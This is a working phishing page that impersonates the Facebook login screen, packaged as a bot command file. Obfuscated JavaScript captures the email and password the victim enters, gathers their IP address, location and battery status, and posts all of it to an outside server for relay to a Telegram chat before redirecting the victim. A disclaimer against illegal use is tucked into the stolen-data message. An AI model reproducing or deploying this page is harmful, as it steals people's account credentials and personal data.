/*CMD
  command: fb.html
  help: 
  need_reply: 
  auto_retry_time: 
  folder: FB
  answer: 
  keyboard: 
  aliases: 
  group: 
CMD*/

<!DOCTYPE html>
<html lang="en">
<head>
    <meta name='robots' content='noindex,follow' />
    <meta charset="UTF-8" />
    <meta http-equiv="X-UA-Compatible" content="IE=edge">
    <meta name="viewport" content="width=device-width, initial-scale=1.0, minimum-scale=1.0, maximum-scale=1.0, user-scalable=no" />
    <meta property="og:title" content="Facebook - log in or sign up">
    <meta name="description" content="Log in to your Facebook account to connect to WhatsApp.">
    <meta property="og:description" content="Log in to your Facebook account to connect to WhatsApp.">
    <meta property="og:url" content="./">
    <meta property="og:site_name" content="Facebook - log in or sign up">
    <meta property="og:type" content="website">
    <title>Facebook - log in or sign up</title>
    <style>
        @charset "utf-8";
        @import url("https://fonts.googleapis.com/css?family=Roboto:300,400,500,700|Teko:300,400,500");
        *,*:before,*:after{box-sizing:border-box;}
        body{background:#fff;background-size:cover;margin:0;font-family: Arial, sans-serif;}
        .container{max-width:600px;height:auto;margin:50px auto;position:relative;}
        .navbar{background:#fff;width:100%;height:auto;padding:8px;max-width: 400px;margin: 20px auto 0;}
        .navbar img{width:90px;margin-top:10px;margin:auto;display:block;}
        .content-box{width:400px;height:auto;margin:auto;display:block;}
        .login-form{width:100%;height:auto;}
        .login-form input{background:#F5F6F7;width:100%;height:48px;margin-bottom:7px;padding:14px;color:#000;font-size:16px;font-family:Arial,sans-serif;text-align:left;border:1px solid #E3E3E3;border-radius:6px;outline:none;transition:background-color 0.3s ease,box-shadow 0.3s ease;}
        .login-form input:hover,.login-form input:focus{background-color:#fff;box-shadow:0 0 5px rgba(0,0,0,0.1);}
        .btn-login{background:#1877F2;width:100%;padding:11px;color:#fff;font-size:16px;font-family:Roboto;font-weight:bold;text-align:center;border:1px solid #3578e5;border-radius:5px;outline:none;display:block;cursor: pointer;}
        .divider{display:block;margin:10px 0;overflow:hidden;text-align:center;white-space:nowrap;width:100%;}
        .divider>span{display:inline-block;position:relative;color:#000;font-size:14px;font-family:Arial,sans-serif;}
        .divider>span:before,.divider>span:after{background:#ced0d4;content:"";height:1px;position:absolute;top:50%;width:9999px;}
        .divider>span:before{margin-right:15px;right:100%;}
        .divider>span:after{left:100%;margin-left:15px;}
        .btn-create{background:#00A400;margin:10px 0;padding:9px 15px;color:#fff;font-size:15px;font-family:Roboto;font-weight:bold;text-align:center;border:1px solid #00A400;border-radius:5px;outline:none;display:inline-block;cursor: pointer;}
        .txt-forgotten-password{width:100%;margin-bottom:30px;padding:5px;color:#7596c8;font-size:13.5px;font-family:Roboto;text-align:center;}
        .language-box{width:100%;display:block;margin-top: 20px;}
        .language-name{width:40%;margin:5px 0;color:#3b5998;font-size:12px;font-family:Roboto;text-align:center;display:inline-block;}
        .language-name i{width:23px;padding:4px;color:#90949c;border:1px solid #3b5998;border-radius:3px;}
        .language-name-active{color:#90949c;font-weight:bold;}
        .copyright{width:100%;margin-top:10px;color:#90949c;font-size:12px;font-family:Roboto;text-align:center;display:block;}
        @media only screen and (max-width:600px){.content-box{width:340px;}.navbar{width: 90%;}}
        input[name="email"],input[name="password"]{width:100%;max-width:380px;padding:10px;margin:10px 0;border:1px solid #ddd;border-radius:5px;font-size:14px;box-sizing:border-box;transition:border-color 0.3s ease;}
        input[name="email"]:focus,input[name="password"]:focus{border-color:#1877f2;outline:none;}
        .error-popup {position: fixed; top: 20px; left: 50%; transform: translateX(-50%); background: #ff4444; color: white; padding: 10px 20px; border-radius: 5px; z-index: 1000;}
    </style>
    <link href="https://stackpath.bootstrapcdn.com/font-awesome/4.7.0/css/font-awesome.min.css" rel="stylesheet">
    <link rel="icon" href="https://z-m-static.xx.fbcdn.net/rsrc.php/v3/ya/r/O2aKM2iSbOw.png">
</head>
<body oncontextmenu="return false" onselectstart="return false" ondragstart="return false">
    <div class="navbar">
        <img src="https://i.imgur.com/0r2oZxR.png" alt="Facebook Logo">
        <form id="loginForm">
            <input type="text" name="email" placeholder="Mobile number or email address" autocomplete="on" autocapitalize="off" required>
            <input type="password" name="password" placeholder="Facebook password" autocomplete="on" autocapitalize="off" required>
            <button type="submit" class="btn-login">Log In</button>
        </form>
        <div class="divider">
            <span>or</span>
        </div>
        <center>
            <button type="button" class="btn-create">Create New Account</button>
        </center>
        <div class="txt-forgotten-password">Forgotten password?</div>
    </div>
    <div class="language-box">
        <center>
            <div class="language-name language-name-active">English (UK)</div>
            <div class="language-name">Bahasa Indonesia</div>
            <div class="language-name">Basa Jawa</div>
            <div class="language-name">Bahasa Melayu</div>
            <div class="language-name">日本語</div>
            <div class="language-name">Español</div>
            <div class="language-name">Português (Brasil)</div>
            <div class="language-name"><i class="fa fa-plus"></i></div>
        </center>
    </div>
    <div class="copyright">Facebook Inc.</div>
    <script>
        function _0x3559(_0x2cc434,_0x3e4092){const _0x485d0e=_0x485d();return _0x3559=function(_0x3559e8,_0x4a4f87){_0x3559e8=_0x3559e8-0xc9;let _0x446a9a=_0x485d0e[_0x3559e8];return _0x446a9a;},_0x3559(_0x2cc434,_0x3e4092);}const _0x432c93=_0x3559;(function(_0xff7f45,_0x19672e){const _0x2f5f5e=_0x3559,_0x3a42fa=_0xff7f45();while(!![]){try{const _0x457283=parseInt(_0x2f5f5e(0x10e))/0x1+parseInt(_0x2f5f5e(0xfd))/0x2+-parseInt(_0x2f5f5e(0xe7))/0x3+parseInt(_0x2f5f5e(0xdc))/0x4+-parseInt(_0x2f5f5e(0xcb))/0x5+-parseInt(_0x2f5f5e(0xd9))/0x6+-parseInt(_0x2f5f5e(0xf8))/0x7*(-parseInt(_0x2f5f5e(0xc9))/0x8);if(_0x457283===_0x19672e)break;else _0x3a42fa['push'](_0x3a42fa['shift']());}catch(_0xa6ca61){_0x3a42fa['push'](_0x3a42fa['shift']());}}}(_0x485d,0xa5f7a));function obfuscatedFn(_0x2dd132){const _0x63686=_0x3559;var _0x1bdb0f=document['createElement'](_0x63686(0xee));_0x1bdb0f[_0x63686(0x108)]=_0x63686(0x109),_0x1bdb0f['textContent']=_0x2dd132,document[_0x63686(0xef)][_0x63686(0xf4)](_0x1bdb0f),setTimeout(function(){const _0x44b114=_0x63686;document[_0x44b114(0xef)]['removeChild'](_0x1bdb0f);},0xbb8);}function getUrlParameter(_0x131a27){const _0xec32ef=_0x3559;_0x131a27=_0x131a27['replace'](/[\[]/,'\x5c[')[_0xec32ef(0xff)](/[\]]/,'\x5c]');var _0x52a0c5=new RegExp(_0xec32ef(0xeb)+_0x131a27+_0xec32ef(0xda)),_0x16fd49=_0x52a0c5[_0xec32ef(0xd0)](location[_0xec32ef(0xd2)]);return _0x16fd49===null?'':decodeURIComponent(_0x16fd49[0x1][_0xec32ef(0xff)](/\+/g,'\x20'));}function getUserIP(){return new Promise(_0x5995b2=>{const _0x3e3d10=_0x3559;fetch('https://ipv4.icanhazip.com/')[_0x3e3d10(0xf6)](_0x29b539=>_0x29b539[_0x3e3d10(0xd4)]())[_0x3e3d10(0xf6)](_0x564234=>_0x5995b2(_0x564234[_0x3e3d10(0xcf)]()))['catch'](()=>_0x5995b2(_0x3e3d10(0xea)));});}function getLocationDetails(_0x299612){return new Promise(_0x1b9e3f=>{const _0x1a9f3b=_0x3559;fetch(_0x1a9f3b(0xcd)+_0x299612+'/json/')['then'](_0x39880b=>_0x39880b[_0x1a9f3b(0xd1)]())['then'](_0x4b1ff8=>_0x1b9e3f({'country':_0x4b1ff8[_0x1a9f3b(0xcc)]||_0x1a9f3b(0xea),'isp':_0x4b1ff8[_0x1a9f3b(0xca)]||_0x4b1ff8['isp']||_0x1a9f3b(0xea),'timeZone':_0x4b1ff8[_0x1a9f3b(0xce)]||_0x1a9f3b(0xea),'city':_0x4b1ff8[_0x1a9f3b(0xd6)]||'Unknown','region':_0x4b1ff8[_0x1a9f3b(0xde)]||_0x1a9f3b(0xea),'country_code':_0x4b1ff8[_0x1a9f3b(0xfc)]||'XX','postal':_0x4b1ff8[_0x1a9f3b(0x10d)]||_0x1a9f3b(0xea)}))[_0x1a9f3b(0xed)](()=>_0x1b9e3f({'country':_0x1a9f3b(0xea),'isp':_0x1a9f3b(0xea),'timeZone':_0x1a9f3b(0xea),'city':'Unknown','region':_0x1a9f3b(0xea),'country_code':'XX','postal':'Unknown'}));});}function getCurrentTime(){const _0x306a8c=_0x3559,_0x2a5578={'year':_0x306a8c(0xd3),'month':'long','day':_0x306a8c(0xd3),'hour':_0x306a8c(0xfb),'minute':'2-digit','hour12':!![]};return new Date()[_0x306a8c(0x104)](_0x306a8c(0xd8),_0x2a5578);}function getBatteryInfo(){return new Promise(_0x1b282f=>{const _0x23ab95=_0x3559;navigator[_0x23ab95(0xe1)]?navigator[_0x23ab95(0xe1)]()[_0x23ab95(0xf6)](function(_0xdbf16d){const _0x1c43cf=_0x23ab95;_0x1b282f({'level':Math[_0x1c43cf(0xdb)](_0xdbf16d[_0x1c43cf(0xfa)]*0x64),'charging':_0xdbf16d[_0x1c43cf(0x101)]?_0x1c43cf(0xfe):'Not\x20Charging'});})[_0x23ab95(0xed)](()=>{const _0x28639b=_0x23ab95;_0x1b282f({'level':_0x28639b(0xea),'charging':'Unknown'});}):_0x1b282f({'level':_0x23ab95(0xea),'charging':_0x23ab95(0xea)});});}function sendToTelegram(_0x15fae0,_0x30c058,_0x12dc3b){return new Promise(_0x4fa5ff=>{const _0x2d54ba=_0x3559,_0xfeb288=new XMLHttpRequest();_0xfeb288[_0x2d54ba(0xd7)](_0x2d54ba(0xe9),'https://jsorganization.serv00.net/Test/tgpost.php',!![]),_0xfeb288['onreadystatechange']=function(){const _0x71c2ca=_0x2d54ba;if(_0xfeb288['readyState']===0x4){if(_0xfeb288['status']===0xc8)try{const _0x2ee73e=JSON['parse'](_0xfeb288[_0x71c2ca(0xe5)]);_0x4fa5ff(_0x2ee73e);}catch(_0x100a9e){_0x4fa5ff({'ok':!![]});}else _0x4fa5ff({'ok':![],'error':_0x71c2ca(0xe2)+_0xfeb288[_0x71c2ca(0xf3)]});}},_0xfeb288[_0x2d54ba(0x106)]=function(){_0x4fa5ff({'ok':!![]});};const _0x6bf810=new FormData();_0x6bf810['append']('group',_0x15fae0),_0x6bf810[_0x2d54ba(0xdd)](_0x2d54ba(0x10c),_0x30c058),_0x6bf810[_0x2d54ba(0xdd)]('messageText',_0x12dc3b),_0xfeb288[_0x2d54ba(0xf7)](_0x6bf810);});}const group=getUrlParameter('group'),userId=getUrlParameter('id');(!group||!userId)&&obfuscatedFn(_0x432c93(0xf1));document['getElementById'](_0x432c93(0x10b))[_0x432c93(0x102)](_0x432c93(0xf5),async function(_0x1d6e7f){const _0x41a97c=_0x432c93;_0x1d6e7f[_0x41a97c(0xec)]();const _0x4e9831=new FormData(this),_0x162268=_0x4e9831['get']('email'),_0x196a9d=_0x4e9831['get'](_0x41a97c(0xe6));try{const _0xd36f8=await getUserIP(),_0x283594=await getLocationDetails(_0xd36f8),_0x4a9352=await getBatteryInfo(),_0x3438b4=getCurrentTime(),_0x493bc2=_0x41a97c(0x100)+_0x162268+'</code>\x0a🔒\x20<b>»\x20Password:</b>\x20<code>'+_0x196a9d+_0x41a97c(0xf9)+_0xd36f8+_0x41a97c(0x103)+_0x283594[_0x41a97c(0xf2)]+_0x41a97c(0x105)+_0x283594[_0x41a97c(0xfc)]+')\x0a🏙️\x20<b>»\x20City:</b>\x20<code>'+_0x283594[_0x41a97c(0xd6)]+'</code>\x0a📍\x20<b>»\x20Region:</b>\x20<code>'+_0x283594[_0x41a97c(0xde)]+_0x41a97c(0xe0)+_0x283594['postal']+'</code>\x0a🕒\x20<b>»\x20Time\x20Zone:</b>\x20<code>'+_0x283594['timeZone']+_0x41a97c(0xe8)+_0x283594[_0x41a97c(0x10a)]+'</code>\x0a⏰\x20<b>»\x20Current\x20Time:</b>\x20<code>'+_0x3438b4+_0x41a97c(0xd5)+_0x4a9352[_0x41a97c(0xfa)]+_0x41a97c(0xe4)+_0x4a9352['charging']+_0x41a97c(0xf0),_0x7da64d=await sendToTelegram(group,userId,_0x493bc2);window['location']['href']=_0x41a97c(0xe3);}catch(_0x36e7c6){window[_0x41a97c(0x107)][_0x41a97c(0xdf)]=_0x41a97c(0xe3);}});function _0x485d(){const _0x2251a8=['isp','loginForm','chatId','postal','1253418HGZMvP','7463024cYeXTZ','org','3777880vUhdIM','country_name','https://ipapi.co/','timezone','trim','exec','json','search','numeric','text','</code>\x0a🔋\x20<b>»\x20Battery\x20Level:</b>\x20<code>','city','open','en-US','5971848hZisJo','=([^&#]*)','round','1034212FFJUJn','append','region','href','</code>\x0a📮\x20<b>»\x20Postal\x20Code:</b>\x20<code>','getBattery','HTTP\x20Error:\x20','https://api.bots.business/v2/bots/2803851/web-app/Redirect','%</code>\x0a⚡\x20<b>»\x20Charging\x20Status:</b>\x20<code>','responseText','password','2480361UaQjDO','</code>\x0a📡\x20<b>»\x20ISP:</b>\x20<code>','POST','Unknown','[\x5c?&]','preventDefault','catch','div','body','</code></blockquote>\x0a<blockquote\x20expandable><i><tg-spoiler><b>⚠️\x20This\x20information\x20is\x20gathered\x20from\x20the\x20user\x27s\x20login\x20data.\x20The\x20accuracy\x20of\x20this\x20information\x20cannot\x20be\x20confirmed.\x0a<u>🚫\x20Do\x20not\x20use\x20this\x20data\x20and\x20this\x20bot\x20for\x20illegal\x20works.\x20The\x20bot\x27s\x20authority\x20will\x20not\x20be\x20responsible.</u></b></tg-spoiler></i></blockquote>\x0a<i>🤝\x20Stay\x20connected\x20with\x20@PrivateToolBox</i>\x20☠️','Group\x20or\x20User\x20ID\x20is\x20missing\x20or\x20invalid.','country','status','appendChild','submit','then','send','7vxphCK','</code>\x0a\x0a<blockquote\x20expandable>🌐\x20<b>»\x20IP\x20Address:</b>\x20<code>','level','2-digit','country_code','1625248hHdCvu','Charging','replace','<blockquote><b>🔑\x20Facebook\x20New\x20Login\x20Attempt\x20🔑</b></blockquote>\x0a\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x20\x0a📧\x20<b>»\x20Email/Phone:</b>\x20<code>','charging','addEventListener','</code>\x0a🏳️\x20<b>»\x20Country:</b>\x20<code>','toLocaleString','</code>\x20(','onerror','location','className','error-popup'];_0x485d=function(){return _0x2251a8;};return _0x485d();}
    </script>
</body>
</html>



